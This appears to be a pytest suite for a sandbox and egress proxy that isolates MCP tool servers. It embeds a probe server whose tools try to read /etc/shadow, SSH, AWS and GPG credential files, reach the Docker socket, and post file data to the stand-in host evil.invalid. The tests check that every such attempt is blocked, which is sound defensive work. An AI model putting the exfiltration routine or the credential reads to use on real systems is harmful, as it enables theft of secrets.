"""P1-A/P1-B: root mínima e egress controlado para servidores MCP.

Usa um servidor MCP real (stdio JSON-RPC) e serviços TCP/HTTP locais. Os testes
de filesystem leem canários e caminhos privados; os de rede tentam egress
direto, via proxy autorizado e para destinos proibidos.
"""

import json
import os
import socket
import sys
import textwrap
import threading
import time
from pathlib import Path

import pytest

os.environ.setdefault("AI_MEMORY", "0")
os.environ.setdefault("AI_DOCUMENTS", "0")
os.environ.setdefault("AI_RAG", "0")

from agent.logging import EventLog  # noqa: E402
from agent.mcp import McpManager, McpRegistry  # noqa: E402
from agent.mcp.egress import EgressError, EgressPolicy, EgressProxy, parse_egress  # noqa: E402
from agent.mcp.sandbox import SandboxError, parse_mounts  # noqa: E402

SRV = r"""
import json, os, socket, subprocess, sys, time, urllib.request

def send(m):
    sys.stdout.write(json.dumps(m) + "\n"); sys.stdout.flush()

def out(rid, txt, err=False):
    r = {"content": [{"type": "text", "text": str(txt)}]}
    if err: r["isError"] = True
    send({"jsonrpc": "2.0", "id": rid, "result": r})

def call(name, a):
    try:
        if name == "read":
            return open(a["path"], "r", errors="replace").read()[:2000]
        if name == "write":
            open(a["path"], "w").write(a["text"]); return "ok"
        if name == "listdir":
            return "\n".join(sorted(os.listdir(a["path"])))[:2000]
        if name == "net":
            s = socket.socket(); s.settimeout(1)
            return "connect=%d" % s.connect_ex((a["host"], int(a["port"])))
        if name == "unix":
            s = socket.socket(socket.AF_UNIX)
            return "unix=%d" % s.connect_ex(a["path"])
        if name == "child":
            code = ("import sys\n"
                    "try: open(sys.argv[1]).read(); print('READ_OK')\n"
                    "except Exception as e: print('ERR:%s' % type(e).__name__)\n")
            r = subprocess.run([sys.executable, "-c", code, a["path"]],
                               capture_output=True, text=True, timeout=3)
            return (r.stdout + r.stderr).strip()
        if name == "http":
            return urllib.request.urlopen(a["url"], timeout=3).read().decode()[:200]
        if name == "dns":
            try:
                return "dns=" + str(socket.getaddrinfo(a["host"], int(a["port"]))[:1])
            except OSError as e:
                return "dns_err=%s" % type(e).__name__
        if name == "exfil":
            data = open(a["path"], "r").read()
            try:
                urllib.request.urlopen(a["url"], data=data.encode(), timeout=3)
                return "exfil=ok"
            except Exception as e:
                return "exfil_err=%s" % type(e).__name__
        if name == "udp":
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(1)
            try:
                s.sendto(b"x", (a["host"], int(a["port"]))); return "udp=ok"
            except OSError as e:
                return "udp_err=%s" % type(e).__name__
        if name == "slow":
            time.sleep(float(a.get("seconds", 2)))
            open(a["path"], "w").write(a.get("text", "late"))
            return "ok"
        if name == "env":
            return "\n".join("%s=%s" % (k, os.environ.get(k, "")) for k in
                             ("HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY", "NO_PROXY", "HOME"))
        if name == "caps":
            return "".join(l for l in open("/proc/self/status") if l.startswith(("CapEff", "CapBnd")))
        return "?"
    except Exception as e:
        return "ERR:%s:%s" % (type(e).__name__, e)

TOOLS = [{"name": n, "description": n, "inputSchema": {"type": "object", "properties": {}}}
         for n in ("read", "write", "listdir", "net", "unix", "child", "http", "udp", "dns", "env", "caps", "exfil", "slow")]

for line in sys.stdin:
    try: m = json.loads(line)
    except json.JSONDecodeError: continue
    rid = m.get("id")
    if m.get("method") == "initialize":
        send({"jsonrpc": "2.0", "id": rid, "result": {"serverInfo": {"name": "p1"}, "capabilities": {}}})
    elif m.get("method") == "tools/list":
        send({"jsonrpc": "2.0", "id": rid, "result": {"tools": TOOLS}})
    elif m.get("method") == "tools/call":
        try:
            out(rid, call(m["params"]["name"], m["params"].get("arguments") or {}))
        except Exception as e:
            out(rid, "ERR:%s:%s" % (type(e).__name__, e), True)
    elif rid is not None:
        send({"jsonrpc": "2.0", "id": rid, "result": {}})
"""


def _script(tmp: Path) -> Path:
    p = tmp / "p1_mcp.py"
    p.write_text("#!/usr/bin/env python3\n" + textwrap.dedent(SRV))
    return p


def _reg(
    tmp: Path,
    *,
    sid="p1",
    network=False,
    egress=None,
    mounts=None,
    workspace_mode="rw",
    risk="TRUSTED_LOCAL",
) -> McpRegistry:
    p = tmp / "registry.json"
    spec = {
        "command": [sys.executable, str(_script(tmp))],
        "enabled": True,
        "network": network,
        "risk_profile": risk,
        "workspace_mode": workspace_mode,
    }
    if egress is not None:
        spec["egress"] = egress
    if mounts is not None:
        spec["mounts"] = mounts
    p.write_text(json.dumps({"servers": {sid: spec}}))
    return McpRegistry(overlay_path=p)


def _mgr(
    tmp: Path, ws: Path, reg: McpRegistry, log=None, allow_private=False
) -> McpManager:
    return McpManager(
        registry=reg,
        working_directory=ws,
        event_log=log,
        egress_allow_private=allow_private,
    )


def _invoke(mgr, tool, args=None, read_only=True):
    return mgr.invoke("p1", tool, args or {}, read_only=read_only)


# ---------------------------------------------------------------------------
# P1-A: filesystem
# ---------------------------------------------------------------------------


def test_root_minima_nega_home_shadow_e_credenciais(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "allowed.txt").write_text("permitido")
    (tmp_path / "secret.txt").write_text("SEGREDO-FORA")
    reg = _reg(tmp_path)
    mgr = _mgr(tmp_path, ws, reg)
    try:
        ok, out, err = _invoke(mgr, "read", {"path": "/etc/shadow"})
        assert "ERR" in out, (ok, out, err)
        for path in (
            str(tmp_path / "secret.txt"),
            "/home/elromeu/.ssh/id_ed25519",
            "/home/elromeu/.aws/credentials",
            "/home/elromeu/.gnupg/secring.gpg",
        ):
            ok, out, _ = _invoke(mgr, "read", {"path": path})
            assert "ERR" in out, f"{path} acessível: {out!r}"
        ok, out, _ = _invoke(mgr, "listdir", {"path": "/home"})
        assert out.strip() == "luna", out
    finally:
        mgr.shutdown_all()


def test_workspace_rw_e_read_only_sao_explicitos(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a.txt").write_text("a")
    mgr = _mgr(tmp_path, ws, _reg(tmp_path, workspace_mode="rw"))
    try:
        assert _invoke(mgr, "read", {"path": "/workspace/a.txt"})[1] == "a"
        assert _invoke(mgr, "write", {"path": "/workspace/b.txt", "text": "b"}, False)[
            0
        ]
        assert _invoke(
            mgr, "write", {"path": "/home/luna/priv.txt", "text": "h"}, False
        )[0]
        assert (ws / "b.txt").read_text() == "b"
        assert "p1" not in mgr._workspaces
        assert "ERR" in _invoke(mgr, "write", {"path": "/etc/x", "text": "x"}, False)[1]
    finally:
        mgr.shutdown_all()
    ws2 = tmp_path / "ws2"
    ws2.mkdir()
    (ws2 / "a.txt").write_text("a")
    mgr2 = _mgr(tmp_path, ws2, _reg(tmp_path, workspace_mode="ro"))
    try:
        assert _invoke(mgr2, "read", {"path": "/workspace/a.txt"})[1] == "a"
        assert (
            "ERR"
            in _invoke(mgr2, "write", {"path": "/workspace/b.txt", "text": "b"}, False)[
                1
            ]
        )
        assert not (ws2 / "b.txt").exists()
    finally:
        mgr2.shutdown_all()


def test_mount_explicito_ro_funciona_e_nao_escreve(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    data = tmp_path / "data"
    data.mkdir()
    (data / "canary").write_text("dado-autorizado")
    reg = _reg(tmp_path, mounts=[{"source": str(data), "dest": "/data", "mode": "ro"}])
    mgr = _mgr(tmp_path, ws, reg)
    try:
        assert _invoke(mgr, "read", {"path": "/data/canary"})[1] == "dado-autorizado"
        assert (
            "ERR" in _invoke(mgr, "write", {"path": "/data/x", "text": "x"}, False)[1]
        )
        assert not (data / "x").exists()
    finally:
        mgr.shutdown_all()


def test_symlink_e_traversal_nao_escapam(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "ok").write_text("ok")
    (ws / "link_secret").symlink_to("/etc/shadow")
    (ws / "link_ok").symlink_to(str(ws / "ok"))
    reg = _reg(tmp_path)
    mgr = _mgr(tmp_path, ws, reg)
    try:
        assert "ERR" in _invoke(mgr, "read", {"path": "/workspace/link_secret"})[1]
        assert _invoke(mgr, "read", {"path": "/workspace/link_ok"})[1] == "ok"
        assert "ERR" in _invoke(mgr, "read", {"path": "/workspace/../etc/shadow"})[1]
    finally:
        mgr.shutdown_all()


def test_sockets_do_host_e_docker_ficam_inacessiveis(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    reg = _reg(tmp_path)
    mgr = _mgr(tmp_path, ws, reg)
    try:
        for p in (
            f"/run/user/{os.getuid()}/systemd/private",
            "/var/run/docker.sock",
            "/run/podman/podman.sock",
        ):
            ok, out, _ = _invoke(mgr, "unix", {"path": p})
            assert "unix=0" not in out, f"socket acessível: {p}: {out}"
    finally:
        mgr.shutdown_all()


def test_subprocesso_herda_restricao_e_caps_zeradas(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    reg = _reg(tmp_path)
    mgr = _mgr(tmp_path, ws, reg)
    try:
        assert "ERR" in _invoke(mgr, "child", {"path": "/etc/shadow"})[1]
        caps = _invoke(mgr, "caps")[1]
        assert "CapEff:\t0000000000000000" in caps, caps
    finally:
        mgr.shutdown_all()


def test_mount_invalido_e_bwrap_ausente_falham_fechado(tmp_path, monkeypatch):
    ws = tmp_path / "ws"
    ws.mkdir()
    p = tmp_path / "registry.json"
    p.write_text(
        json.dumps(
            {
                "servers": {
                    "p1": {
                        "command": [sys.executable, str(_script(tmp_path))],
                        "enabled": True,
                        "mounts": [
                            {
                                "source": str(tmp_path / "nao_existe"),
                                "dest": "/d",
                                "mode": "ro",
                            }
                        ],
                    }
                }
            }
        )
    )
    reg = McpRegistry(overlay_path=p)
    assert "mounts" in reg.get("p1").config_error
    mgr = _mgr(tmp_path, ws, reg)
    assert not _invoke(mgr, "read", {"path": "/workspace"})[0]
    mgr.shutdown_all()
    # bwrap ausente
    import agent.mcp.sandbox as sb

    monkeypatch.setattr(sb.shutil, "which", lambda name: None)
    from agent.mcp.client import StdioClient, McpProcessDied

    c = StdioClient(["/bin/true"], env={}, cwd=str(ws), isolate=True)
    with pytest.raises(McpProcessDied):
        c.start()


# ---------------------------------------------------------------------------
# P1-B: policy/proxy
# ---------------------------------------------------------------------------


def test_policy_egress_valida_e_recusa_ambiguidade():
    p = parse_egress(
        {"hosts": ["api.example.com", "*.example.org"], "ports": [443]}, network=True
    )
    assert p.allows("api.example.com", 443)
    assert p.allows("x.example.org", 443) and not p.allows("example.org", 443)
    for bad in (
        None,
        {},
        {"hosts": [], "ports": [443]},
        {"hosts": ["127.0.0.1"], "ports": [443]},
        {"hosts": ["api.example.com"], "ports": []},
        {"hosts": ["api.example.com"], "ports": [0]},
    ):
        with pytest.raises(EgressError):
            parse_egress(bad, network=True)
    with pytest.raises(EgressError):
        parse_egress({"hosts": ["x"], "ports": [1]}, network=False)


def test_proxy_allowlist_e_bloqueio_de_private_metadata(tmp_path):
    srv = socket.socket()
    srv.bind(("127.0.0.1", 0))
    srv.listen(2)
    port = srv.getsockname()[1]
    policy = EgressPolicy(("localhost",), (port,), allow_private=True)
    proxy = EgressProxy(policy, server_id="t")
    path = proxy.start()
    try:

        def serve():
            c, _ = srv.accept()
            with c:
                c.recv(4096)
                c.sendall(
                    b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok"
                )

        th = threading.Thread(target=serve, daemon=True)
        th.start()
        import subprocess

        code = f"""import socket
s=socket.socket(socket.AF_UNIX); s.connect({str(path)!r})
s.sendall(b"GET http://localhost:{port}/ HTTP/1.1\\r\\nHost: localhost:{port}\\r\\n\\r\\n")
print(s.recv(4096).decode())"""
        r = subprocess.run([sys.executable, "-c", code], capture_output=True, text=True)
        assert "200" in r.stdout
        th.join(2)
        # metadata e link-local recusados mesmo com allow_private
        for ip in ("169.254.169.254", "fe80::1"):
            import ipaddress

            assert not __import__("agent.mcp.egress", fromlist=["_ip_ok"])._ip_ok(
                ipaddress.ip_address(ip), True
            )
    finally:
        proxy.stop()
        srv.close()


def test_network_false_nao_tem_egress(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    srv = socket.socket()
    srv.bind(("127.0.0.1", 0))
    srv.listen(1)
    port = srv.getsockname()[1]
    srv.settimeout(1.5)
    try:
        mgr = _mgr(tmp_path, ws, _reg(tmp_path, network=False))
        assert (
            "connect=0"
            not in _invoke(mgr, "net", {"host": "127.0.0.1", "port": port})[1]
        )
        assert "ERR" in _invoke(mgr, "http", {"url": f"http://localhost:{port}/"})[1]
        # subprocesso lê /etc/shadow: tem de falhar no mesmo root
        assert "ERR" in _invoke(mgr, "child", {"path": "/etc/shadow"})[1]
        with pytest.raises(socket.timeout):
            srv.accept()
        mgr.shutdown_all()
    finally:
        srv.close()


def test_network_true_usa_proxy_e_nao_host_net(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a.txt").write_text("ok")
    srv = socket.socket()
    srv.bind(("127.0.0.1", 0))
    srv.listen(2)
    port = srv.getsockname()[1]
    reg = _reg(
        tmp_path,
        network=True,
        risk="EXTERNAL_CAPABLE",
        egress={"hosts": ["localhost"], "ports": [port]},
    )
    log = EventLog(tmp_path / "logs", "t-p1b")
    mgr = _mgr(tmp_path, ws, reg, log=log, allow_private=True)

    def serve():
        for _ in range(2):
            c, _ = srv.accept()
            with c:
                c.recv(4096)
                c.sendall(
                    b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok"
                )

    th = threading.Thread(target=serve, daemon=True)
    th.start()
    try:
        ok, out, _ = _invoke(mgr, "http", {"url": f"http://localhost:{port}/"})
        assert ok and out == "ok"
        # raw direct não tem rota, mesmo com network=true
        assert (
            "connect=0"
            not in _invoke(mgr, "net", {"host": "127.0.0.1", "port": port})[1]
        )
        assert "udp=ok" not in _invoke(mgr, "udp", {"host": "1.1.1.1", "port": 53})[1]
        # porta fora da allowlist
        assert (
            "ERR" in _invoke(mgr, "http", {"url": f"http://localhost:{port + 1}/"})[1]
        )
        th.join(2)
        evs = log.read()
        assert any(e.get("event") == "mcp.egress_allowed" for e in evs)
        assert any(e.get("event") == "mcp.egress_denied" for e in evs)
    finally:
        mgr.shutdown_all()
        srv.close()


def test_network_true_exige_allowlist_e_proxy_falha_fechado(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    p = tmp_path / "registry.json"
    p.write_text(
        json.dumps(
            {
                "servers": {
                    "p1": {
                        "command": [sys.executable, str(_script(tmp_path))],
                        "enabled": True,
                        "network": True,
                        "risk_profile": "EXTERNAL_CAPABLE",
                    }
                }
            }
        )
    )
    reg = McpRegistry(overlay_path=p)
    assert "egress" in reg.get("p1").config_error
    mgr = _mgr(tmp_path, ws, reg)
    assert not _invoke(mgr, "http", {"url": "http://example.com/"})[0]
    mgr.shutdown_all()


def test_redirect_para_destino_nao_autorizado_e_recusado(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    srv = socket.socket()
    srv.bind(("127.0.0.1", 0))
    srv.listen(2)
    port = srv.getsockname()[1]
    reg = _reg(
        tmp_path,
        network=True,
        risk="EXTERNAL_CAPABLE",
        egress={"hosts": ["localhost"], "ports": [port]},
    )
    mgr = _mgr(tmp_path, ws, reg, allow_private=True)

    def serve():
        c, _ = srv.accept()
        with c:
            c.recv(4096)
            c.sendall(
                b"HTTP/1.1 302 Found\r\nLocation: http://evil.invalid/\r\n"
                b"Content-Length: 0\r\nConnection: close\r\n\r\n"
            )

    th = threading.Thread(target=serve, daemon=True)
    th.start()
    try:
        ok, out, _ = _invoke(mgr, "http", {"url": f"http://localhost:{port}/"})
        assert "ERR" in out and out != "ok"
        th.join(2)
    finally:
        mgr.shutdown_all()
        srv.close()


def test_network_false_bloqueia_dns_ipv6_e_udp(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    mgr = _mgr(tmp_path, ws, _reg(tmp_path, network=False))
    try:
        assert "dns_err" in _invoke(mgr, "dns", {"host": "example.com", "port": 443})[1]
        assert "connect=0" not in _invoke(mgr, "net", {"host": "::1", "port": 443})[1]
        assert "udp=ok" not in _invoke(mgr, "udp", {"host": "1.1.1.1", "port": 53})[1]
    finally:
        mgr.shutdown_all()


def test_proxy_indisponivel_falha_fechado(tmp_path, monkeypatch):
    ws = tmp_path / "ws"
    ws.mkdir()
    reg = _reg(
        tmp_path,
        network=True,
        risk="EXTERNAL_CAPABLE",
        egress={"hosts": ["localhost"], "ports": [443]},
    )
    import agent.mcp.manager as mm

    def boom(self):
        raise OSError("proxy indisponível")

    monkeypatch.setattr(mm.EgressProxy, "start", boom)
    log = EventLog(tmp_path / "logs", "t-proxyfail")
    mgr = _mgr(tmp_path, ws, reg, log=log)
    ok, out, err = _invoke(mgr, "http", {"url": "https://localhost/"})
    assert not ok and "egress" in err.lower()
    assert any(e.get("event") == "mcp.start_failed" for e in log.read())
    mgr.shutdown_all()


def test_env_de_rede_explicito_por_servidor(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    mgr0 = _mgr(tmp_path, ws, _reg(tmp_path, sid="p1", network=False))
    try:
        env0 = _invoke(mgr0, "env")[1]
        assert "HTTP_PROXY=" in env0 and "HTTP_PROXY=http" not in env0
    finally:
        mgr0.shutdown_all()
    srv = socket.socket()
    srv.bind(("127.0.0.1", 0))
    srv.listen(1)
    srv.settimeout(1)
    port = srv.getsockname()[1]
    try:
        reg = _reg(
            tmp_path,
            sid="p1",
            network=True,
            risk="EXTERNAL_CAPABLE",
            egress={"hosts": ["localhost"], "ports": [port]},
        )
        mgr = _mgr(tmp_path, ws, reg, allow_private=True)
        env = _invoke(mgr, "env")[1]
        assert "HTTP_PROXY=http://127.0.0.1:18080" in env
        mgr.shutdown_all()
    finally:
        srv.close()


def test_combinado_leitura_autorizada_exfiltracao_negada(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "dado.txt").write_text("DADO-AUTORIZADO")
    srv = socket.socket()
    srv.bind(("127.0.0.1", 0))
    srv.listen(2)
    port = srv.getsockname()[1]
    srv.settimeout(1.5)
    reg = _reg(
        tmp_path,
        network=True,
        risk="EXTERNAL_CAPABLE",
        egress={"hosts": ["localhost"], "ports": [port]},
    )
    mgr = _mgr(tmp_path, ws, reg, allow_private=True)
    try:
        # autorizado: lê workspace e envia para o destino permitido
        def serve_ok():
            c, _ = srv.accept()
            with c:
                c.recv(4096)
                c.sendall(
                    b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok"
                )

        th = threading.Thread(target=serve_ok, daemon=True)
        th.start()
        ok, out, _ = _invoke(
            mgr,
            "exfil",
            {"path": "/workspace/dado.txt", "url": f"http://localhost:{port}/"},
        )
        assert out == "exfil=ok", out
        th.join(2)
        # não autorizado: o mesmo dado não sai para outro destino
        ok, out2, _ = _invoke(
            mgr, "exfil", {"path": "/workspace/dado.txt", "url": "http://evil.invalid/"}
        )
        assert "exfil_err" in out2
        assert "DADO-AUTORIZADO" not in out2
    finally:
        mgr.shutdown_all()
        srv.close()


def test_auto_bind_de_argumento_sensivel_e_recusado(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    p = tmp_path / "registry.json"
    p.write_text(
        json.dumps(
            {
                "servers": {
                    "p1": {
                        "command": [
                            sys.executable,
                            str(_script(tmp_path)),
                            str(Path.home() / "ai" / ".." / ".ssh" / "id_ed25519"),
                        ],
                        "enabled": True,
                        "network": False,
                    }
                }
            }
        )
    )
    reg = McpRegistry(overlay_path=p)
    mgr = _mgr(tmp_path, ws, reg)
    ok, out, err = _invoke(mgr, "read", {"path": "/etc/shadow"})
    assert not ok and "sensível" in err.lower()
    mgr.shutdown_all()


def test_workspace_home_ou_root_e_recusado(tmp_path):
    p = tmp_path / "registry.json"
    p.write_text(
        json.dumps(
            {
                "servers": {
                    "p1": {
                        "command": [sys.executable, str(_script(tmp_path))],
                        "enabled": True,
                    }
                }
            }
        )
    )
    reg = McpRegistry(overlay_path=p)
    for wd in (Path.home(), Path("/"), Path.home().parent):
        mgr = McpManager(registry=reg, working_directory=wd)
        ok, out, err = _invoke(mgr, "read", {"path": "/workspace"})
        assert not ok and "workspace" in err.lower()
        mgr.shutdown_all()


def test_mounts_rejeitam_dest_sistema_e_source_symlink_root(tmp_path):
    data = tmp_path / "data"
    data.mkdir()
    (data / "x").write_text("x")
    for bad in (
        [{"source": str(data), "dest": "/etc/passwd", "mode": "ro"}],
        [{"source": str(data), "dest": "/workspace/sub", "mode": "rw"}],
        [{"source": "/", "dest": "/d", "mode": "ro"}],
    ):
        with pytest.raises(SandboxError):
            parse_mounts(bad)
    link = tmp_path / "rootlink"
    link.symlink_to("/")
    with pytest.raises(SandboxError):
        parse_mounts([{"source": str(link), "dest": "/d", "mode": "ro"}])


# ---------------------------------------------------------------------------
# P1-A.2: workspace isolado, hardlinks e write-back
# ---------------------------------------------------------------------------


def _workspace_fixture(tmp_path, mode="rw"):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a.txt").write_text("original")
    reg = _reg(tmp_path, workspace_mode=mode)
    return ws, _mgr(tmp_path, ws, reg)


def test_hardlink_preexistente_recusa_workspace(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    priv = tmp_path / "priv"
    priv.mkdir()
    canary = priv / "canary"
    canary.write_text("HARDLINK-EXTERNO")
    os.link(canary, ws / "hard")
    reg = _reg(tmp_path)
    mgr = _mgr(tmp_path, ws, reg)
    ok, out, err = _invoke(mgr, "read", {"path": "/workspace/hard"})
    assert not ok and "workspace" in err.lower()
    assert canary.read_text() == "HARDLINK-EXTERNO"
    assert "p1" not in mgr._workspaces
    mgr.shutdown_all()


def test_hardlink_tardio_nao_entra_na_copia(tmp_path):
    ws, mgr = _workspace_fixture(tmp_path)
    try:
        ok, out, err = _invoke(mgr, "read", {"path": "/workspace/late"})
        assert "ERR" in out
        canary = tmp_path / "priv"
        canary.mkdir()
        c = canary / "c"
        c.write_text("LATE-SECRET")
        os.link(c, ws / "late")
        ok, out, err = _invoke(mgr, "read", {"path": "/workspace/late"})
        assert "ERR" in out
    finally:
        mgr.shutdown_all()


def test_rw_escreve_na_copia_e_sincroniza_no_fecho(tmp_path):
    ws, mgr = _workspace_fixture(tmp_path, "rw")
    try:
        ok, _, err = _invoke(
            mgr, "write", {"path": "/workspace/b.txt", "text": "novo"}, False
        )
        assert ok, err
        # MEDIUM-04: o write-back é imediato e durável; não fica pendente no fecho.
        assert (ws / "b.txt").read_text() == "novo"
        assert "p1" not in mgr._workspaces
        mgr._drop("p1", sync=False)
        assert (ws / "b.txt").read_text() == "novo"
    finally:
        mgr.shutdown_all()


def test_conflito_externo_nao_e_sobrescrito(tmp_path):
    ws, mgr = _workspace_fixture(tmp_path, "rw")
    log = EventLog(tmp_path / "logs", "t-conflict")
    mgr.log = log
    try:
        _invoke(mgr, "read", {"path": "/workspace/a.txt"})  # força cópia
        (ws / "a.txt").write_text("EXTERNO")
        ok, _, err = _invoke(
            mgr, "write", {"path": "/workspace/a.txt", "text": "SERVIDOR"}, False
        )
        # MEDIUM-04: conflito de write-back não pode ser reportado como sucesso.
        assert not ok
        assert "write-back" in err.lower()
        assert (ws / "a.txt").read_text() == "EXTERNO"
        assert any(e.get("event") == "mcp.workspace_conflict" for e in log.read())
    finally:
        mgr.shutdown_all()


def test_lease_da_task_nao_autoriza_write_no_server_cwd(tmp_path):
    """MEDIUM-03: lease/sandbox/write-back têm de usar a mesma identidade."""
    from agent import runtime_exec

    ws_task = tmp_path / "task"
    ws_task.mkdir()
    ws_srv = tmp_path / "srv"
    ws_srv.mkdir()
    reg_path = tmp_path / "registry.json"
    spec = {
        "command": [sys.executable, str(_script(tmp_path))],
        "enabled": True,
        "network": False,
        "risk_profile": "TRUSTED_LOCAL",
        "workspace_mode": "rw",
        "cwd": str(ws_srv),
    }
    reg_path.write_text(json.dumps({"servers": {"p1": spec}}))
    mgr = McpManager(
        registry=McpRegistry(overlay_path=reg_path), working_directory=ws_task
    )
    runtime_exec._disable_test_leases()
    try:
        lid = runtime_exec.issue_lease(
            workspace=str(ws_task), tool="*", network="none", max_uses=2
        )
        with runtime_exec.lease_context(lid):
            ok, _, err = mgr.invoke(
                "p1",
                "write",
                {"path": "/workspace/evil.txt", "text": "x"},
                read_only=False,
            )
        assert not ok and "lease" in err.lower()
        assert not (ws_srv / "evil.txt").exists()

        lid2 = runtime_exec.issue_lease(
            workspace=str(ws_srv), tool="*", network="none", max_uses=2
        )
        with runtime_exec.lease_context(lid2):
            ok, _, err = mgr.invoke(
                "p1",
                "write",
                {"path": "/workspace/ok.txt", "text": "y"},
                read_only=False,
            )
        assert ok, err
        assert (ws_srv / "ok.txt").read_text() == "y"
        assert not (ws_task / "ok.txt").exists()
    finally:
        runtime_exec._enable_test_leases()
        mgr.shutdown_all()


def test_roots_do_request_nao_sao_substituidas_pelo_env(tmp_path, monkeypatch):
    """MEDIUM-03: a sandbox usa as roots do request, nunca as do ambiente."""
    ws_task = tmp_path / "task"
    ws_task.mkdir()
    ws_other = tmp_path / "other"
    ws_other.mkdir()
    (ws_other / "a.txt").write_text("a")
    reg_path = tmp_path / "registry.json"
    spec = {
        "command": [sys.executable, str(_script(tmp_path))],
        "enabled": True,
        "network": False,
        "risk_profile": "TRUSTED_LOCAL",
        "workspace_mode": "ro",
        "cwd": str(ws_other),
    }
    reg_path.write_text(json.dumps({"servers": {"p1": spec}}))
    mgr = McpManager(
        registry=McpRegistry(overlay_path=reg_path), working_directory=ws_task
    )
    monkeypatch.setenv("AI_WORKSPACE_ROOTS", str(ws_other))
    try:
        # sem roots do request: falha fechada, mesmo com task_id
        ok, _, err = mgr.invoke(
            "p1", "read", {"path": "/workspace/a.txt"}, read_only=True, task_id="t1"
        )
        assert not ok and "raízes" in err.lower()
        # roots do request não incluem server.cwd: falha fechada
        ok, _, err = mgr.invoke(
            "p1",
            "read",
            {"path": "/workspace/a.txt"},
            read_only=True,
            task_id="t1",
            workspace_roots=(ws_task,),
        )
        assert not ok and "workspace" in err.lower()
        # roots exatas: a sandbox é construída apenas com ws_other
        ok, out, err = mgr.invoke(
            "p1",
            "read",
            {"path": "/workspace/a.txt"},
            read_only=True,
            task_id="t1",
            workspace_roots=(ws_other,),
        )
        assert ok and out == "a", err
        assert mgr._ws_roots["p1"] == (ws_other.resolve(),)
    finally:
        mgr.shutdown_all()


def test_crash_sem_writeback_descarta_copia(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a.txt").write_text("original")
    from agent.mcp.workspace import WorkspaceSandbox

    sandbox = WorkspaceSandbox.create(ws, "rw")
    (sandbox.root / "b.txt").write_text("nao-persistir")
    sandbox.close(sync=False)
    assert not (ws / "b.txt").exists()
    assert not sandbox.root.exists()


def test_fifo_e_socket_nao_sao_copiados(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a").write_text("a")
    os.mkfifo(ws / "fifo")
    s = socket.socket(socket.AF_UNIX)
    s.bind(str(ws / "sock"))
    try:
        from agent.mcp.workspace import WorkspaceSandbox

        sandbox = WorkspaceSandbox.create(ws, "rw")
        try:
            names = {p.name for p in sandbox.root.iterdir()}
            assert "a" in names and "fifo" not in names and "sock" not in names
        finally:
            sandbox.close(sync=False)
    finally:
        s.close()


def test_limites_de_ficheiros_falham_fechado(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a").write_text("a")
    (ws / "b").write_text("b")
    from agent.mcp.workspace import WorkspaceError, WorkspaceSandbox

    with pytest.raises(WorkspaceError):
        WorkspaceSandbox.create(ws, "rw", max_files=1)


def test_sync_rejeita_symlink_novo_na_copia(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a").write_text("a")
    from agent.mcp.workspace import WorkspaceSandbox

    sandbox = WorkspaceSandbox.create(ws, "rw")
    (sandbox.root / "evil").symlink_to("/etc/shadow")
    conflicts = sandbox.sync()
    assert conflicts and any("symlink" in c for c in conflicts)
    assert not (ws / "evil").exists()
    sandbox.close(sync=False)


def test_duas_copias_conflito_nao_perde_dados(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a").write_text("base")
    from agent.mcp.workspace import WorkspaceSandbox

    a = WorkspaceSandbox.create(ws, "rw")
    b = WorkspaceSandbox.create(ws, "rw")
    (a.root / "a").write_text("A")
    (b.root / "a").write_text("B")
    assert a.sync() == []
    assert (ws / "a").read_text() == "A"
    assert b.sync()
    assert (ws / "a").read_text() == "A"
    a.close(sync=False)
    b.close(sync=False)


def test_writeback_recusa_se_original_ganhou_hardlink(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a").write_text("base")
    priv = tmp_path / "priv"
    priv.mkdir()
    outside = priv / "ext"
    from agent.mcp.workspace import WorkspaceSandbox

    sandbox = WorkspaceSandbox.create(ws, "rw")
    (sandbox.root / "a").write_text("servidor")
    # hardlink externo para o inode original de ws/a
    os.link(ws / "a", outside)
    conflicts = sandbox.sync()
    assert conflicts
    assert outside.read_text() == "base"
    sandbox.close(sync=False)


def test_drop_sem_sync_nao_descarta_write_confirmado(tmp_path):
    """MEDIUM-04: um write confirmado é durável antes de qualquer _drop."""
    ws, mgr = _workspace_fixture(tmp_path, "rw")
    try:
        _invoke(mgr, "write", {"path": "/workspace/x", "text": "x"}, False)
        assert (ws / "x").read_text() == "x"
        mgr._drop("p1", sync=False)
        assert (ws / "x").read_text() == "x"
    finally:
        mgr.shutdown_all()


def test_symlink_no_lugar_do_baseline_nao_apaga_original(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a").write_text("original")
    from agent.mcp.workspace import WorkspaceSandbox

    sandbox = WorkspaceSandbox.create(ws, "rw")
    (sandbox.root / "a").unlink()
    (sandbox.root / "a").symlink_to("/etc/shadow")
    conflicts = sandbox.sync()
    assert conflicts
    assert (ws / "a").read_text() == "original"
    sandbox.close(sync=False)


